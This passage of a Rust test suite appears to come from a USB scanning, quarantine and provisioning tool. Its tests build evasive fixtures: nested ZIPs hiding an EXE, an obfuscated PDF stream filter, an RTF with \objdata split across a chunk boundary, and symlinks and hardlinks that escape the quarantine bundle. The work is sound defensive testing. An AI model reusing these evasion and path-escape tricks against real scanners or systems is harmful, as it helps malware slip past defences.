        ("word/media/stealth.png", &nested_evil_zip),
    ]);
    let nz_findings = inspect_file_bytes("nested_zip.docx", &docx_nested_zip);
    assert!(
        nz_findings
            .iter()
            .any(|f| f.kind == ThreatKind::ExecutableBinary && f.quarantine_recommended),
        "Nested ZIP containing EXE inside OOXML must escalate to ExecutableBinary: {:?}",
        nz_findings
    );
    assert!(disarm_ooxml_bytes(&docx_nested_zip, "docx").is_err());

    // 4. Nested ZIP depth > MAX_NESTED_ZIP_DEPTH (depth 3 archive) must fail closed
    let lvl3 = build_zip_bytes(&[("deep.txt", b"hidden deep")]);
    let lvl2 = build_zip_bytes(&[("lvl3.zip", &lvl3)]);
    let lvl1 = build_zip_bytes(&[("lvl2.zip", &lvl2)]);
    let outer = build_zip_bytes(&[("lvl1.zip", &lvl1)]);
    let depth_findings = inspect_file_bytes("depth3.zip", &outer);
    assert!(
        depth_findings.iter().any(|f| {
            f.kind == ThreatKind::ZipBombOrEncrypted
                && f.quarantine_recommended
                && f.detected_magic.as_deref() == Some("ZIP/DepthLimit")
        }),
        "Depth-3 nested ZIP must fail closed with ZIP/DepthLimit, got {:?}",
        depth_findings
    );

    // 5. PDF non-Flate risky stream filter (/ASCIIHexDecode, including #XX escape) must fail closed
    let pdf_hex_stream =
        b"%PDF-1.7\n1 0 obj\n<< /Filter /A#53CIIHexDecode /Length 8 >>\nstream\n4142433E\nendstream\nendobj\n%%EOF\n";
    let pdf_findings = inspect_file_bytes("obfuscated.pdf", pdf_hex_stream);
    assert!(
        pdf_findings.iter().any(|f| {
            f.kind == ThreatKind::PdfActiveContent
                && f.severity == ThreatSeverity::High
                && f.detected_magic.as_deref() == Some("PDF/StreamLimit")
        }),
        "PDF with risky non-Flate /ASCIIHexDecode filter must fail closed: {:?}",
        pdf_findings
    );
}

#[test]
fn v335_clean_usb_filtered_partial_quarantine_and_verify_readonly_reparse() {
    // 1. clean_usb_filtered: quarantine ExecutableBinary & MaliciousShortcutLnk while keeping InjectedUnauthorizedFile
    let usb = tempdir().unwrap();
    let kp = generate_ed25519_keypair();
    fs::write(usb.path().join("keep.txt"), b"sealed clean doc").unwrap();
    let seal = seal_usb(usb.path(), &kp.signing_key_hex, "LAB", false).unwrap();
    assert!(seal.sealed);

    fs::write(usb.path().join("added_doc.txt"), b"user dropped doc after seal").unwrap();
    fs::write(usb.path().join("virus.exe"), b"MZ\x90\x00").unwrap();
    fs::write(usb.path().join("trap.lnk"), b"shortcut").unwrap();

    let report = clean_usb_filtered(usb.path(), Some(&kp.verifying_key_hex), |finding| {
        finding.kind != ThreatKind::InjectedUnauthorizedFile
    })
    .unwrap();
    assert_eq!(report.quarantined_count, 2);
    assert!(!usb.path().join("virus.exe").exists());
    assert!(!usb.path().join("trap.lnk").exists());
    assert!(
        usb.path().join("added_doc.txt").exists(),
        "Filtered finding must remain on USB when predicate returns false"
    );

    // 2. CORE-M4: Safe intra-bundle relative symlink restores cleanly; escaping symlink/hardlink rejected
    #[cfg(unix)]
    {
        let external = tempdir().unwrap();
        let ext_secret = external.path().join("outside_secret.txt");
        fs::write(&ext_secret, b"OUTSIDE_SECRET").unwrap();

        let bundle_usb = tempdir().unwrap();
        let ok_bundle = bundle_usb.path().join(".usbat_quarantine/GoodApp.app.quarantined");
        fs::create_dir_all(ok_bundle.join("Contents/MacOS")).unwrap();
        fs::create_dir_all(ok_bundle.join("Contents/Resources")).unwrap();
        fs::write(ok_bundle.join("Contents/Resources/info.txt"), b"inside app").unwrap();
        std::os::unix::fs::symlink(
            "../Resources/info.txt",
            ok_bundle.join("Contents/MacOS/alias_info"),
        )
        .unwrap();

        let restored = restore_from_quarantine(
            bundle_usb.path(),
            "GoodApp.app.quarantined",
            Some("GoodApp.app"),
        )
        .unwrap();
        assert_eq!(restored.restored_to, "GoodApp.app");
        let restored_link = bundle_usb.path().join("GoodApp.app/Contents/MacOS/alias_info");
        assert!(fs::symlink_metadata(&restored_link).unwrap().file_type().is_symlink());
        assert_eq!(fs::read_to_string(&restored_link).unwrap(), "inside app");

        // Escaping relative symlink (../../../outside_secret.txt) must be rejected
        let esc_bundle = bundle_usb.path().join(".usbat_quarantine/EscRel.app.quarantined");
        fs::create_dir_all(esc_bundle.join("Contents/MacOS")).unwrap();
        std::os::unix::fs::symlink(
            "../../../outside_secret.txt",
            esc_bundle.join("Contents/MacOS/bad_link"),
        )
        .unwrap();
        let err_rel = restore_from_quarantine(
            bundle_usb.path(),
            "EscRel.app.quarantined",
            Some("EscRel.app"),
        )
        .unwrap_err();
        assert_eq!(err_rel.code, ErrorCode::Err02InvalidInput);

        // Escaping hardlink inside bundle (on same filesystem) must be rejected
        let hl_outside = bundle_usb.path().join("host_same_fs.txt");
        fs::write(&hl_outside, b"EXTERNAL_HL").unwrap();
        let hl_bundle = bundle_usb.path().join(".usbat_quarantine/HardLink.app.quarantined");
        fs::create_dir_all(hl_bundle.join("Contents")).unwrap();
        fs::hard_link(&hl_outside, hl_bundle.join("Contents/leaked.txt")).unwrap();
        let err_hl = restore_from_quarantine(
            bundle_usb.path(),
            "HardLink.app.quarantined",
            Some("HardLink.app"),
        )
        .unwrap_err();
        assert_eq!(err_hl.code, ErrorCode::Err02InvalidInput);
    }

    // 3. CORE-H3: >64 MiB sparse RTF with \objdata split across 1 MiB chunk boundary
    {
        let large_usb = tempdir().unwrap();
        let rtf_path = large_usb.path().join("boundary_trap.rtf");
        let mut f = File::create(&rtf_path).unwrap();
        f.write_all(br"{\rtf1\ansi ").unwrap();
        f.seek(SeekFrom::Start(1024 * 1024 - 3)).unwrap();
        f.write_all(br"\objdata 0105}").unwrap();
        f.seek(SeekFrom::Start(65 * 1024 * 1024)).unwrap();
        f.write_all(b"}").unwrap();
        drop(f);

        let large_scan = scan_usb(large_usb.path(), None).unwrap();
        assert!(
            large_scan.findings.iter().any(|f| {
                f.kind == ThreatKind::OfficeMacroOrActive && f.relative_path == "boundary_trap.rtf"
            }),
            "Large >64 MiB RTF with \\objdata spanning 1 MiB chunk boundary must be caught: {:?}",
            large_scan.findings
        );
    }

    // 4. VerifyEngine volume_readonly, reparse dir, label, and serial SHA-256 enforcement
    let drive = MockBackend::sample_removable_usb('E');
    let mut ro_req = ProvisionRequest {
        target_drive_letter: 'E',
        expected_volume_guid: drive.volume_guid.clone(),
        expected_serial: drive.serial_number.clone(),
        confirmed_drive_letter: 'E',
        volume_label: "USB_RO_TEST".to_string(),
        data_dir_name: "DATA_2345ABCD".to_string(),
        profile: ProvisionProfile::ReadOnlyDistribution,
        format_mode: FormatMode::QuickNtfs,
        allow_fixed_usb_override: false,
        allow_lab_vhdx_bus: false,
        include_autorun_icon: false,
        bitlocker: None,
        signing_key_hex: Some(kp.signing_key_hex.clone()),
        operator_id: "op".to_string(),
        workstation_name: "ws".to_string(),
        unit_id: "U1".to_string(),
        dry_run: false,
    };

    let backend_ro = MockBackend::with_drives(vec![drive.clone()]);
    ProvisionPipeline::execute(&backend_ro, &ro_req, None, |_| {}).unwrap();
    assert_eq!(
        VerifyEngine::verify(&backend_ro, 'E', Some(&kp.verifying_key_hex)).status,
        VerifyStatus::Pass
    );
    backend_ro.set_volume_readonly('E', false).unwrap();
    let v_ro_fail = VerifyEngine::verify(&backend_ro, 'E', Some(&kp.verifying_key_hex));
    assert_eq!(v_ro_fail.status, VerifyStatus::Fail);
    assert!(v_ro_fail.checks.iter().any(|c| c.check_id == "CHK-07" && !c.passed));

    let backend_rep = MockBackend::with_drives(vec![drive]);
    ro_req.profile = ProvisionProfile::DataOnlyNoExec;
    ProvisionPipeline::execute(&backend_rep, &ro_req, None, |_| {}).unwrap();
    backend_rep.inject_reparse_dir('E', "DATA_2345ABCD");
    let v_rep = VerifyEngine::verify(&backend_rep, 'E', Some(&kp.verifying_key_hex));
    assert_eq!(v_rep.status, VerifyStatus::Tampered);
    assert!(v_rep.checks.iter().any(|c| c.check_id == "CHK-09" && !c.passed));
}

